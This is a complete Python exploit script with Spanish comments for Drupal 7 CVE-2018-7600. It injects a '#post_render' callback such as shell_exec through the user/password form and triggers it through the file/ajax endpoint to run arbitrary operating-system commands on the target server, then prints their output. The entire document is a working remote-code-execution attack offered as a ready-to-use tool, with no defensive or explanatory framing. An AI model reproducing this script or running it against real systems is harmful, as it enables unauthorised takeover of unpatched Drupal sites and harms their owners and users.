#!/usr/bin/env python3
import requests
import json
import sys
import re

def execute_command(url, command, function="shell_exec"):
    """
    Ejecuta un comando en el servidor Drupal vulnerable
    """
    print(f"[*] Ejecutando: {command}")
    print(f"[*] Función PHP: {function}")
    
    # Paso 1: Obtener form_build_id
    get_params = {
        'q': 'user/password',
        'name[#post_render][]': function,
        'name[#type]': 'markup',
        'name[#markup]': command
    }
    
    post_params = {
        'form_id': 'user_pass',
        '_triggering_element_name': 'name',
        '_triggering_element_value': '',
        'opz': 'E-mail new Password'
    }
    
    try:
        r = requests.post(url, params=get_params, data=post_params, verify=False, timeout=30)
    except Exception as e:
        print(f"[-] Error en primer request: {e}")
        return None
    
    # Extraer form_build_id
    soup_match = re.search(r'form_build_id" value="([^"]+)"', r.text)
    if not soup_match:
        print("[-] No se pudo encontrar form_build_id")
        return None
    
    form_build_id = soup_match.group(1)
    print(f"[+] Form ID: {form_build_id}")
    
    # Paso 2: Ejecutar el comando
    get_params = {'q': f'file/ajax/name/#value/{form_build_id}'}
    post_params = {'form_build_id': form_build_id}
    
    try:
        r = requests.post(url, params=get_params, data=post_params, verify=False, timeout=30)
    except Exception as e:
        print(f"[-] Error en segundo request: {e}")
        return None
    
    print("\n" + "="*60)
    print("RESPUESTA COMPLETA:")
    print("="*60)
    print(r.text)
    print("="*60)
    
    # Intentar extraer output
    try:
        data = json.loads(r.text)
        if isinstance(data, list) and len(data) > 0:
            if 'data' in data[0] and data[0]['data']:
                print("\n" + "="*40)
                print("OUTPUT DEL COMANDO:")
                print("="*40)
                print(data[0]['data'])
                print("="*40)
                return data[0]['data']
            else:
                print("\n[i] Comando ejecutado, pero sin output en campo 'data'")
                return ""
    except json.JSONDecodeError:
        print("\n[-] La respuesta no es JSON válido")
    
    return None

def main():
    if len(sys.argv) < 2:
        print("Uso: python3 drupal_exploit_new.py <url> [comando] [función]")
        print("Ejemplo: python3 drupal_exploit_new.py http://10.99.99.6/drupal/ 'whoami' 'shell_exec'")
        sys.exit(1)
    
    url = sys.argv[1]
    command = sys.argv[2] if len(sys.argv) > 2 else "whoami"
    function = sys.argv[3] if len(sys.argv) > 3 else "shell_exec"
    
    print("\n" + "="*60)
    print("EXPLOIT DRUPAL 7 - CVE-2018-7600")
    print("="*60)
    
    execute_command(url, command, function)

if __name__ == "__main__":
    main()
